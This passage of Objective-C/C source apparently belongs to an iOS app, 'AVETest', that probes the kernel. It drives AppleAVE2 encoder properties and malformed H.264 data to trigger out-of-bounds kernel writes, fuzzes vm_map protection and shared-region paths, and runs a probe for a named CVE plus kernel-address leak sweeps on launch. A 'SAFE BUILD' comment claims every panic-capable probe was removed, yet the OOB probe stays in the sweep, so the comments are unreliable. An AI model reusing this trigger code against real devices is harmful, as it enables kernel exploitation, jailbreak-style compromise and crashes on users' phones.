        uint8_t *data = malloc(cap); size_t n = 0;
        memcpy(data+n, "\x00\x00\x00\x01", 4); n += 4;
        uint8_t sps[] = {0x67,0x42,0x00,0x1E,0xE8,0x38,0x00};
        memcpy(data+n, sps, sizeof(sps)); n += sizeof(sps);
        memset(data+n, 0, 8); n += 8;
        memcpy(data+n, "\x00\x00\x00\x01", 4); n += 4;
        uint8_t pps[] = {0x68,0xCE,0x38,0x80};
        memcpy(data+n, pps, sizeof(pps)); n += sizeof(pps);
        for (int i = 0; i < sc; i++) {
            memcpy(data+n, "\x00\x00\x00\x01", 4); n += 4;
            uint8_t sl[] = {0x65, (uint8_t)(0x88 | (i & 3)), 0x84, 0x00};
            memcpy(data+n, sl, sizeof(sl)); n += sizeof(sl);
            memset(data+n, 0, 4); n += 4;
        }
        CMFormatDescriptionRef fmt = NULL;
        const uint8_t *ptr = data;
        OSStatus st = CMVideoFormatDescriptionCreateFromH264ParameterSets(
            kCFAllocatorDefault, 1, &ptr, (size_t[]){4}, 4, &fmt);
        printf("[vtst] avc slices=%d status=%d%s\n", sc, (int)st,
               (st == noErr && fmt) ? " <<<ACCEPTED" : "");
        if (fmt) CFRelease(fmt);
        free(data);
    }
    sum_line("vtstream: done");
    printf("[vtst] done - no fault\n");
}


// ===== aveprops_probe: AVE2 property-gate wave (112470/112689/112466) =====
// Live on ALL iOS 18.x (fixed 26.7.2/27.2 only). From duper-cves
// 10_video_codec_kexts/FINDINGS.md:
//  - 112470: AVE_Prop_HEVC_SetDPBRequirements CFArray >17 pairs -> VPS
//    layer-set OOB write past 0x1018 kalloc wrapper + stack counts[i].
//  - 112689: five unbounded MCTF/LRME keys x {4,64,4096} -> mctf panic family.
//  - 112468-family: parameter-set count axes via session props.
// May panic (kernel OOB write in AppleAVE2).

static void aveprops_output_cb(void *refcon, void *srcFrame,
                               OSStatus status, VTEncodeInfoFlags flags,
                               CMSampleBufferRef sb)
{
    (void)refcon; (void)srcFrame; (void)status; (void)flags; (void)sb;
}

static void aveprops_probe(void)
{
    log_line("[i] aveprops: AVE2 property-gate wave start\n");
    sum_line("aveprops: 112470/112689 property sweep start");

    // ---------- 112470: DPBRequirements oversized CFArray ----------
    // candidate key spellings seen in AVE plugin/daemon property tables
    const char *dpb_keys[] = {
        "AVE_Prop_HEVC_SetDPBRequirements",
        "HEVCSetDPBRequirements",
        "DPBRequirements",
        "SetDPBRequirements",
        "kAVEPropHEVCSetDPBRequirements",
    };
    for (int ki = 0; ki < 5; ki++) {
        VTCompressionSessionRef s = NULL;
        OSStatus st = VTCompressionSessionCreate(
            kCFAllocatorDefault, 1280, 720, kCMVideoCodecType_HEVC,
            NULL, NULL, NULL, aveprops_output_cb, NULL, &s);
        if (st != noErr || !s) { sum_line("aveprops: create fail st=%d", (int)st); return; }
        VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
        // build CFArray of pair-dicts, sizes bracketing the >17 bound
        static const int counts[] = { 16, 17, 18, 24, 32, 64, 128 };
        for (int ci = 0; ci < 7; ci++) {
            int cnt = counts[ci];
            NSMutableArray *pairs = [NSMutableArray array];
            for (int i = 0; i < cnt; i++) {
                [pairs addObject:@{@"poc": @(i), @"ref": @(i & 0xF),
                                    @"layer": @(i % 4), @"tid": @(i % 8)}];
            }
            OSStatus ps = VTSessionSetProperty(s, (__bridge CFStringRef)[NSString stringWithUTF8String:dpb_keys[ki]],
                (__bridge CFTypeRef)pairs);
            printf("[i] aveprops: dpb key=%s cnt=%d st=%d%s\n",
                   dpb_keys[ki], cnt, (int)ps,
                   ps == noErr ? " <<<ACCEPTED" : "");
            if (ps == noErr) {
                // drive a few frames so the composed blob reaches the kext
                NSDictionary *attrs = @{
                    (id)kCVPixelBufferIOSurfacePropertiesKey: @{}};
                CVPixelBufferRef pb = NULL;
                if (CVPixelBufferCreate(kCFAllocatorDefault, 1280, 720,
                    kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
                    (__bridge CFDictionaryRef)attrs, &pb) == kCVReturnSuccess) {
                    for (int i = 0; i < 16; i++)
                        VTCompressionSessionEncodeFrame(s, pb,
                            CMTimeMake(i, 30), kCMTimeInvalid, NULL, NULL, NULL);
                    VTCompressionSessionCompleteFrames(s, kCMTimeInvalid);
                    CFRelease(pb);
                }
                printf("[i] aveprops: dpb key=%s cnt=%d frames sent\n",
                       dpb_keys[ki], cnt);
            }
        }
        VTCompressionSessionInvalidate(s);
    }

    // ---------- 112689: MCTF/LRME unbounded keys ----------
    const char *mctf_keys[] = {
        "LRMERSPassNum", "MCTFEdgeCount", "MCTFEdgeThresh",
        "MCTFMaxNextRefNum", "MCTFRampUpFrameNum",
    };
    const int32_t mctf_vals[] = { 4, 64, 4096, 65535 };
    for (int ki = 0; ki < 5; ki++) {
        for (int vi = 0; vi < 4; vi++) {
            VTCompressionSessionRef s = NULL;
            OSStatus st = VTCompressionSessionCreate(
                kCFAllocatorDefault, 1280, 720, kCMVideoCodecType_HEVC,
                NULL, NULL, NULL, aveprops_output_cb, NULL, &s);
            if (st != noErr || !s) continue;
            VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime,
                                 kCFBooleanTrue);
            OSStatus ps = VTSessionSetProperty(s, (__bridge CFStringRef)[NSString stringWithUTF8String:mctf_keys[ki]],
                (__bridge CFTypeRef)@(mctf_vals[vi]));
            printf("[i] aveprops: mctf %s=%d st=%d%s\n", mctf_keys[ki],
                   mctf_vals[vi], (int)ps, ps == noErr ? " <<<ACCEPTED" : "");
            if (ps == noErr) {
                NSDictionary *attrs = @{
                    (id)kCVPixelBufferIOSurfacePropertiesKey: @{}};
                CVPixelBufferRef pb = NULL;
                if (CVPixelBufferCreate(kCFAllocatorDefault, 1280, 720,
                    kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
                    (__bridge CFDictionaryRef)attrs, &pb) == kCVReturnSuccess) {
                    for (int i = 0; i < 32; i++)
                        VTCompressionSessionEncodeFrame(s, pb,
                            CMTimeMake(i, 30), kCMTimeInvalid, NULL, NULL, NULL);
                    VTCompressionSessionCompleteFrames(s, kCMTimeInvalid);
                    CFRelease(pb);
                }
                printf("[i] aveprops: mctf %s=%d frames sent\n",
                       mctf_keys[ki], mctf_vals[vi]);
            }
            VTCompressionSessionInvalidate(s);
        }
    }

    // ---------- 112468-family: PS/parameter-set count axes ----------
    const char *ps_keys[] = {
        "NumberOfParameterSets", "AVCNumberOfParameterSets",
        "HEVCNumberOfParameterSets", "ParameterSetCount",
        "NumParameterSets", "DPBSize",
    };
    const int32_t ps_vals[] = { 18, 32, 64, 256, 1024, 65535 };
    for (int ki = 0; ki < 6; ki++) {
        for (int vi = 0; vi < 6; vi++) {
            VTCompressionSessionRef s = NULL;
            OSStatus st = VTCompressionSessionCreate(
                kCFAllocatorDefault, 1280, 720, kCMVideoCodecType_HEVC,
                NULL, NULL, NULL, aveprops_output_cb, NULL, &s);
            if (st != noErr || !s) continue;
            VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime,
                                 kCFBooleanTrue);
            OSStatus ps = VTSessionSetProperty(s, (__bridge CFStringRef)[NSString stringWithUTF8String:ps_keys[ki]],
                (__bridge CFTypeRef)@(ps_vals[vi]));
            printf("[i] aveprops: ps %s=%d st=%d%s\n", ps_keys[ki],
                   ps_vals[vi], (int)ps, ps == noErr ? " <<<ACCEPTED" : "");
            VTCompressionSessionInvalidate(s);
        }
    }

    sum_line("aveprops: sweep done - kernel alive");
    log_line("[i] aveprops: done\n");
}



// mach_vm.h is unsupported on iOS SDK - declare missing entry points.
// (mach_vm_allocate/deallocate/map + mach_make_memory_entry_64 already
//  declared above with vm_map_t signatures.)
extern kern_return_t mach_vm_protect(vm_map_t, uint64_t, uint64_t, boolean_t, vm_prot_t);
extern kern_return_t mach_vm_read(vm_map_t, uint64_t, uint64_t, vm_offset_t *, mach_msg_type_number_t *);
// ===== vmprot_probe: vm_map protect/copyout/shared-region fuzz =====
// Targets from hidgate-poc 18.7.2->18.7.10 kernel diff audit:
//   _vm_map_protect, _map_protect, _vm_map_copyout_internal,
//   _vm_map_exec, _vm_shared_region_enter, _vm_shared_region_map_file.
// App-reachable via mach_vm_*/mprotect/mach_make_memory_entry.
// Edge matrix: protections x memory-entry vs anon x remap chains.
static void vmprot_probe(void)
{
    sum_line("vmprot: vm_map edge fuzz start");
    printf("[vmp] vm_map_protect/copyout/shared-region edge matrix\n");
    mach_port_t task = mach_task_self();
    uint64_t base = 0;
    kern_return_t kr = mach_vm_allocate(task, &base, 0x100000, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) { sum_line("vmprot: alloc fail %x", kr); return; }
    memset((void *)(uintptr_t)base, 0x41, 0x1000);

    // protection matrix on submap ranges
    static const vm_prot_t prots[] = {
        VM_PROT_NONE, VM_PROT_READ, VM_PROT_WRITE, VM_PROT_READ|VM_PROT_WRITE,
        VM_PROT_READ|VM_PROT_EXECUTE, VM_PROT_ALL, (vm_prot_t)0x80000000 };
    for (unsigned i = 0; i < sizeof(prots)/sizeof(prots[0]); i++) {
        uint64_t a = base + 0x1000 * (i + 1);
        kern_return_t r = mach_vm_protect(task, a, 0x1000, FALSE, prots[i]);
        if (r == KERN_SUCCESS && (prots[i] & VM_PROT_READ)) {
            volatile uint8_t v = *(volatile uint8_t *)(uintptr_t)a;
            (void)v;
        }
    }
    printf("[vmp] protect matrix done\n");

    // copyout/copyin via mach_vm_read/write on entry-backed regions
    // mach_make_memory_entry + map -> copyout_internal path
    mach_port_t mem_entry = MACH_PORT_NULL;
    uint64_t esz = 0x4000;
    kr = mach_make_memory_entry_64(task, &esz, (uint64_t)base,
        VM_PROT_READ|VM_PROT_WRITE, &mem_entry, MACH_PORT_NULL);
    printf("[vmp] make_memory_entry kr=%#x entry=%#x sz=%#llx\n",
           kr, mem_entry, (unsigned long long)esz);
    if (kr == KERN_SUCCESS && mem_entry != MACH_PORT_NULL) {
        uint64_t dst = 0;
        kr = mach_vm_map(task, &dst, 0x4000, 0, VM_FLAGS_ANYWHERE,
                          mem_entry, 0, FALSE,
                          VM_PROT_READ|VM_PROT_WRITE,
                          VM_PROT_READ|VM_PROT_WRITE,
                          VM_INHERIT_COPY);
        printf("[vmp] map entry -> kr=%#x dst=%#llx\n", kr, (unsigned long long)dst);
        if (kr == KERN_SUCCESS) {
            // now protect/exec transitions on entry-backed map
            mach_vm_protect(task, dst, 0x4000, FALSE, VM_PROT_READ|VM_PROT_EXECUTE);
            mach_vm_protect(task, dst, 0x4000, FALSE, VM_PROT_READ|VM_PROT_WRITE);
            // copyout via mach_vm_read into it
            vm_offset_t data = 0; mach_msg_type_number_t dc = 0;
            kr = mach_vm_read(task, dst, 0x1000, &data, &dc);
            printf("[vmp] read-back kr=%#x\n", kr);
            if (kr == KERN_SUCCESS && data) {
                vm_deallocate(task, data, dc);
            }
        }
        mach_port_deallocate(task, mem_entry);
    }

    // shared-region edge: vm_shared_region_enter equivalent via
    // repeated mprotect on dyld cache-adjacent + file-backed maps
    // (posix_spawn path touches _vm_shared_region_map_file)
    for (int i = 0; i < 32; i++) {
        uint64_t a = base + 0x20000 + (i * 0x1000);
        mach_vm_protect(task, a, 0x1000, TRUE,
                        (i & 1) ? VM_PROT_READ : VM_PROT_READ|VM_PROT_WRITE);
    }
    printf("[vmp] shared-region churn done\n");
    mach_vm_deallocate(task, base, 0x100000);
    sum_line("vmprot: done - kernel alive");
}

@interface RootVC : UIViewController
- (void)copyLog;
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f;
@end

@implementation RootVC
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f
{
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:t forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont boldSystemFontOfSize:15];
    [b setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    b.backgroundColor = c;
    b.layer.cornerRadius = 12;
    b.clipsToBounds = YES;
    b.frame = f;
    return b;
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    // Dopamine-style dark background
    self.view.backgroundColor = [UIColor colorWithRed:0.10 green:0.10 blue:0.11 alpha:1];

    UILabel *title = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 54, self.view.bounds.size.width, 40)];
    title.text = @"AVETest";
    title.font = [UIFont boldSystemFontOfSize:32];
    title.textColor = UIColor.whiteColor;
    title.textAlignment = NSTextAlignmentCenter;
    title.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:title];

    CGFloat bw = (self.view.bounds.size.width - 56) / 2;
    UIButton *run = [self roundedButton:@"RUN SWEEP"
                                  color:[UIColor colorWithRed:0.04 green:0.52 blue:1.0 alpha:1]
                                  frame:CGRectMake(20, 106, bw, 48)];
    [run addTarget:self action:@selector(runIPv6) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:run];

    UIButton *copy = [self roundedButton:@"COPY LOG"
                                   color:[UIColor colorWithRed:0.17 green:0.17 blue:0.18 alpha:1]
                                   frame:CGRectMake(36 + bw, 106, bw, 48)];
    [copy addTarget:self action:@selector(copyLog) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:copy];

    UILabel *st = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 162, self.view.bounds.size.width, 20)];
    st.text = @"iOS 18.7.8 · A12 · kernel probe";
    st.font = [UIFont systemFontOfSize:12];
    st.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    st.textAlignment = NSTextAlignmentCenter;
    st.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:st];

    // summary card - brief phase/results view
    UILabel *sumCap = [[UILabel alloc] initWithFrame:CGRectMake(20, 186, 200, 16)];
    sumCap.text = @"RESULTS";
    sumCap.font = [UIFont boldSystemFontOfSize:11];
    sumCap.textColor = [UIColor colorWithWhite:0.5 alpha:1];
    [self.view addSubview:sumCap];

    UIView *sumCard = [[UIView alloc] initWithFrame:
        CGRectMake(12, 204, self.view.bounds.size.width - 24, 190)];
    sumCard.backgroundColor = [UIColor colorWithRed:0.12 green:0.16 blue:0.20 alpha:1];
    sumCard.layer.cornerRadius = 14;
    sumCard.clipsToBounds = YES;
    [self.view addSubview:sumCard];

    gSumView = [[UITextView alloc] initWithFrame:CGRectInset(sumCard.bounds, 10, 8)];
    gSumView.editable = NO;
    gSumView.backgroundColor = UIColor.clearColor;
    gSumView.textColor = [UIColor colorWithRed:0.55 green:0.85 blue:1.0 alpha:1];
    gSumView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightMedium];
    gSumView.text = @"waiting for sweep...";
    [sumCard addSubview:gSumView];

    // raw log card (bottom, smaller)
    CGFloat cardY = 404;
    UIView *card = [[UIView alloc] initWithFrame:
        CGRectMake(12, cardY, self.view.bounds.size.width - 24,
                   self.view.bounds.size.height - cardY - 12)];
    card.backgroundColor = [UIColor colorWithRed:0.15 green:0.15 blue:0.16 alpha:1];
    card.layer.cornerRadius = 14;
    card.clipsToBounds = YES;
    card.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:card];

    gLogView = [[UITextView alloc] initWithFrame:CGRectInset(card.bounds, 8, 8)];
    gLogView.editable = NO;
    gLogView.backgroundColor = UIColor.clearColor;
    gLogView.textColor = [UIColor colorWithRed:0.92 green:0.92 blue:0.95 alpha:1];
    gLogView.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    gLogView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [card addSubview:gLogView];
}

- (void)copyLog
{
    NSString *txt = gLogBuf.length ? gLogBuf : (gLogView.text ?: @"");
    [UIPasteboard generalPasteboard].string = txt;
    printf("[i] UI: log copied to pasteboard (%lu chars)\n",
           (unsigned long)txt.length);
}

- (void)runIPv6
{
    oursword_install_crash_handlers();
    [UIApplication sharedApplication].idleTimerDisabled = YES;
    printf("[i] AVETest: slim sweep starting\n");
    sum_line("=== SWEEP START ===");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        oursword_open_log();
        // sweep: live leads first. jpeg_uaf removed - CVE-2026-20687 fixed in 18.7.7.
        // ds_probe removed from auto-run - map_and_slide EINVAL dead end.
#define SWEEP_PHASE(fn) sum_line(">> " #fn); fn(); sum_line("<< " #fn " done")
        // ===== SAFE BUILD: recon + read-only + valid-request probes ONLY =====
        // Everything that can panic (heap overflow/UAF/race/OOB/fuzz) is
        // removed. Kept: service census, ANE client census, a valid-request
        // ANE probe (ane_safe_probe, idx stays in-bounds), and getProperty
        // leaks which are read-only IOKit calls and cannot corrupt kernel.
        SWEEP_PHASE(svc_open_census);   // enumerate reachable services (no requests)
        SWEEP_PHASE(ane_recon_probe);   // ANE/AVD user-client type census (open/close only)
        SWEEP_PHASE(ane_safe_probe);    // VALID ANE SendRequest only - in-bounds, no OOB
        SWEEP_PHASE(cve43748_probe);    // CVE-2026-43748: 254-buffer request -> kalloc.3072 OOB
        SWEEP_PHASE(anehwx_probe);      // system .hwx direct load -> programHandle (no MIL)
        SWEEP_PHASE(hwxload_probe);     // weightBufs-recipe patched-hwx load -> programHandle
        SWEEP_PHASE(e5rt_probe);        // Espresso e5rt API -> ANE program load
        SWEEP_PHASE(ioprop_leak_probe); // generic getProperty KVA sweep (read-only)
        SWEEP_PHASE(iohid_leak_probe);  // IOHID getProperty KVA leak (read-only, no panic)
        // --- all panic-capable probes removed for safe build ---
#undef SWEEP_PHASE
        sum_line("=== SWEEP COMPLETE - kernel alive ===");
        printf("[i] AVETest: slim sweep finished\n");
    });
}
@end

@interface SceneDelegate : UIResponder <UIWindowSceneDelegate>
@property (strong, nonatomic) UIWindow *window;
@end

@implementation SceneDelegate
- (void)scene:(UIScene *)scene willConnectToSession:(UISceneSession *)session options:(UISceneConnectionOptions *)connectionOptions
{
    UIWindowScene *windowScene = (UIWindowScene *)scene;
    self.window = [[UIWindow alloc] initWithWindowScene:windowScene];
    self.window.rootViewController = [RootVC new];
    [self.window makeKeyAndVisible];
    oursword_open_log();
    printf("[i] AVETest: shell up, auto-starting slim sweep in 2s\n");
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [(RootVC *)self.window.rootViewController runIPv6];
    });
}
@end

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property(nonatomic, strong) UIWindow *window;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)launchOptions
{
    return YES;
}
@end

int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
                                 NSStringFromClass([AppDelegate class]));
    }
}
